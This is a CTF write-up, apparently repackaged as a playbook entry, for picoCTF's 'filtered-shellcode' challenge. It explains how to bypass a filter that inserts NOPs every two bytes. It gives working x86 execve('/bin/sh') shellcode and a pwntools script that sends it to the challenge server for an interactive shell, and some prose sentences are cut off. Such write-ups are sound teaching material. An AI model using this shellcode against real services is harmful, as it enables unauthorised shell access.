# filtered-shellcode

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE768D952E83BF89`
> Repository: apoirrier/CTFs-writeups
> Original path: PicoCTF/Pwn/filtered-shellcode.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/PicoCTF/Pwn/filtered-shellcode.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** picoCTF
**Difficulty:** 

## Description

We are given the executable running on the server. By decompiling it with Ghidra, we can see that the main function asks us for code to run (a maximum of 1000 bytes) then pass it to the execute function: I have renamed some variables for a better understanding. Basically, our shellcode is copied into the auStack44 variable except that every 2 bytes, 2 other bytes with value 0x90 are added. It corresponds to the nop instruction, so it does nothing except cutting our shellcode in series of 2 bytes. It means we need to write a shellcode with instructions at most 2 bytes long.

## Concept

Reproduce the documented solution for filtered-shellcode and recover the flag.

## Objective

Reproduce the documented solution for filtered-shellcode and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Shellcode basics
- Solution

## Tools

netcat, python, pwntools, ghidra

## Phases

### exploitation: Shellcode basics

Before writing a shellcode with only 2 bytes instructions, we want to understand how a shellcode is created. There are a lot of tutorials on the web, for instance this one. To summarize, the objective is to call execve("/bin/sh", NULL, NULL). To do so, there are several steps: put the "/bin/sh" string on the stack, so that esp points to it; put the arguments in the correct registers (in our case, the pointer to "/bin/sh" in ebx, and setting ecx and edx to 0); call the syscall corresponding to ex

Documented artifact:
; Push //bin/sh on stack (one more slash to avoid null byte)
xor eax, eax
push eax
push `n/sh`
push `//bi`

; Set parameters
mov ebx, esp
xor ecx, ecx
xor edx, edx

; call execve
mov al, 11
int 0x80

; exit
mov al, 1
xor ebx, ebx
int 0x80

### exploitation: Solution

With this shellcode, almost all instructions are at most two-bytes long. The only problem are pushing //bin/sh on the stack. Well for this I have a simple solution: I build the string in registers and push it on the stack. Concretely, given eax initialised to 0, I add to al the first byte of my target. Then I multiply eax by 16 and by 16 again, so the first value is now on the second byte of eax. Note also that I added some nop dummy instructions when an instruction is only 1 byte long so I alwa

```python
from pwn import *

shellcode = """
/* Set registers to 0 */
xor eax, eax
xor ebx, ebx
xor ecx, ecx
xor edx, edx

/* Build the stack with //bin/sh */
mov bl, 16 /* This register will hold the value 16 for shifting bytes */
/* First null bytes */
push ecx
nop
/* Then n/sh (ie bytes 110, 47, 115, 104) */
mov al, 104
mul ebx
mul ebx
mov al, 115
mul ebx
mul ebx
mov al, 47
mul ebx
mul ebx
mov al, 110
push eax
nop

/* Then //bi (ie bytes 47, 47, 98, 105) */
xor eax, eax
mov al, 105
mul ebx
mul ebx
mov al, 98
mul ebx
mul ebx
mov al, 47
mul ebx
mul ebx
mov al, 47
push eax
nop

/* syscall */
xor eax, eax
mov al, 11
mov ebx, esp
int 0x80

/* exit */
mov al,1
xor ebx, ebx
int 0x80
"""

print(asm(shellcode))

with open("out", "wb") as f:
    f.write(asm(shellcode))

sh = remote("mercury.picoctf.net", 37853)
sh.recvuntil(b"run:")
sh.sendline(asm(shellcode))
sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `PicoCTF/Pwn/filtered-shellcode.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/PicoCTF/Pwn/filtered-shellcode.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
